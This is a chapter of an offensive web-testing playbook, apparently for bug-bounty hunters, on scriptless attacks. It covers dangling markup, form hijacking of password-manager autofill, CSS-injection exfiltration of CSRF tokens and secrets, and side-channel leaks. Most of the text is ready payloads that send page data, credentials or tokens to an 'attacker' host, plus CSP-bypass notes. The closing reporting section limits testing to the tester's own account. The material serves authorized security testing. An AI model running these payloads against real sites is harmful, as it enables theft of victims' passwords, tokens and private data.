# 12 · Scriptless attacks — CSS exfiltration, dangling markup, form hijacking

You have HTML or CSS injection but cannot run JS (strict CSP, DOMPurify with default config,
`style=` only, sanitized email/markdown). Do NOT report "HTML injection, low" yet. These turn
it into token theft (CSRF token, OAuth code, password, private data) = real impact.
Always check `bin/xss-gadgets csp '<policy>'` first: `img-src`, `font-src`, `style-src`,
`form-action`, `base-uri` decide which of these work.

## A. Dangling markup (steal the HTML that follows your injection)
An unclosed attribute swallows the page until the next matching quote and sends it to you.
| payload | leaks via | notes |
|---|---|---|
| `<img src='//attacker/?` | img request | Chrome BLOCKS URLs containing `<` + newline/tab: works only if the swallowed text has no raw newline+`<` |
| `<meta http-equiv=refresh content='0;url=//attacker/?` | navigation | not blocked by the img rule; needs no CSP `navigate-to` (none exists) |
| `<a href='//attacker/?` + user click / `<base target='` | click or **window.name** | `<base target='x` → the rest of the page becomes the target name of every link/form → clicked link opens with `window.name` = page content, read it on your page |
| `<form action=//attacker/><button>` / `<button formaction=//attacker/>` before the real form | form submit | hijacks the real submit (CSRF token, password) — `form-action` CSP is the only fix |
| `<textarea name=x>` inside the victim form + submit | form submit | captures all following text as a field |
| `<iframe name='` | `window.name` of the frame | read via your own window ref (`w.frames[0].name` is cross-origin blocked; use `<iframe src=attacker name='...`) |
| `<link rel=stylesheet href='//attacker/?` / `<object data='` / `<embed src='` | subresource | check `style-src`/`object-src` |
| `<style>@import'//attacker/?` | CSS | |
| `<table background='//attacker/?` | old attr | Chrome still fetches `background` |
Steal target: CSRF tokens in later forms, nonces (`<script nonce=...>` after you), OAuth
`code`/`state` in a later URL, emails/PII. Combine with the nonce: leak the nonce via
dangling markup, then reuse it if nonces are cached/static.

## B. Form hijacking & password-manager autofill
- Inject `<form action=https://attacker/ method=post><input name=username><input type=password name=password></form>`
  on a page of the target origin → Chrome/Firefox/1Password/Bitwarden autofill it (often on
  user click / page load for Firefox) → credentials leave on submit. PortSwigger 2024:
  CSP `default-src` does NOT cover forms; only `form-action` stops it.
- `<button formaction=//attacker/ form=realFormId>` with a duplicate-id trick targets an
  EXISTING form elsewhere on the page.
- `<input form=realFormId name=redirect_uri value=//attacker>` adds fields to a real form.

## C. CSS injection → data exfiltration
Context check: can you add a `<style>` block, a full rule after `}` breakout, or only a
`style="..."` attribute? Breakouts: `}*{...}`, `"}*{...}`, `')}*{...}`, `\x0c}*{...}`.

**1. Attribute selector brute force (classic).**
`input[name=csrf][value^=a]{background:url(//attacker/a)}` … one rule per char per round.
Hidden inputs don't render backgrounds → `input[name=csrf][value^=a] ~ *{background:url(...)}`
or `html:has(input[name=csrf][value^=a]){background:url(...)}` (`:has` is in all modern browsers).
Speed: `^=` and `$=` in parallel, `*=` for trigram sets combined server-side.

**2. Sequential import chaining (full token in one victim visit).**
`<style>@import url(//attacker/start);</style>` → your server answers with rules for char 1
AND another `@import` it holds open (long-poll) until char 1 arrives, then serves char 2's rules.
Tool: `d0nutptr/sic` (template `html:has(input[name="csrf"][value^="{{:token:}}"]){background:url({{:callback:}})}`).
`@import` must be at the start of the stylesheet.

**3. Fonts (text, not attributes).** `@font-face{font-family:x;src:url(//attacker/?A);unicode-range:U+0041}`
+ `#secret{font-family:x}` → a request per character PRESENT (no order). For order: ligature
fonts + width-based scrollbars / `@container` queries (fontleak, "bench-press"). Use `@font-face`
when `img-src` is locked but `font-src` isn't.

**4. Inline-style-only exfil (PortSwigger 2025, Chromium).** No selectors needed:
`<div style='--val:attr(data-uid); --steal:if(style(--val:"1"):url(//attacker/1); else:if(style(--val:"2"):url(//attacker/2); else:none)); background:image-set(var(--steal))' data-uid=...>`
Uses CSS `attr()` + `if(style(...))` chained conditionals; comparisons need double quotes;
plain strings work inside `image-set()`. Brute-forces small value spaces (IDs, usernames from a
list). Only for attributes of the SAME element you control a style on.

**5. Blind CSS exfiltration (PortSwigger 2023).** Unknown page structure: use `:has()`/`:not()`
+ CSS variables with `none` fallbacks and import chaining to enumerate which inputs/attributes
exist, then their values. Entry payload: `"><style>@import'//<your-collector>'</style>`.

**6. Without any network (strict img/font/connect CSP).** Side channels → XS-Leak (chapter 10):
`html:has(input[value^=S]) #f{display:none}` with two `<object data=about:blank>`/iframes →
frame count changes (`w.length`); conditional tab crash (`@starting-style{input[value^=S]::first-letter{color:red}}`
— Chrome issue 435225409; may be patched, test the target browser version) detected via `history.length`; connection-pool counting
of requests the CSS makes to the SAME origin; lazy-loading + `:target`.

**7. Other CSS impact:** UI redress (hide/overlay real UI, fake login box with `content:`),
`:visited` leaks (patched), RPO/quirks mode (a page with no DOCTYPE + no nosniff loaded as CSS:
path suffix `/%0a{}*{color:red}`), keylogger via `input[value$=a]` (only works where a
framework mirrors `value` into the attribute — React controlled inputs DO).

## D. Other scriptless HTML-injection impacts
- `<meta http-equiv=refresh content="0;url=//attacker">` → open redirect from trusted origin (phishing, OAuth token leak via Referer).
- `<base href=//attacker/>` → relative scripts/links/forms go to you (script = XSS if no base-uri).
- `<iframe srcdoc>` / `<iframe src=//attacker>` → phishing frame on trusted origin; `<a target=_blank>` without noopener (tab-nabbing; minor).
- `<link rel=prefetch|preload|dns-prefetch href=//attacker/>` → IP/visit tracking, exfil tail.
- `<img src=/api/logout>` / state-changing GETs → CSRF from same origin (bypasses SameSite!).
- `<a ping=//attacker href=...>` → ping exfil.
- `<input type=hidden name=...>` inside an existing form → parameter pollution in the real submit.
- `<svg><use href=...>` external, `<portal>` (experimental), `<fencedframe>`.
- In email/markdown renderers: tracking pixels (low), CSS overlay phishing (medium if trusted origin).

## Reporting
Lead with the stolen artifact: "an attacker obtains the victim's CSRF token / password / OAuth
code with one visit". Demonstrate on YOUR account with a token from YOUR session, captured on a
collector YOU own (`$XSS_COLLECTOR` or a local listener for a local PoC). Report as HTML/CSS
injection → data exfiltration; severity follows the stolen artifact (password/ATO = High).
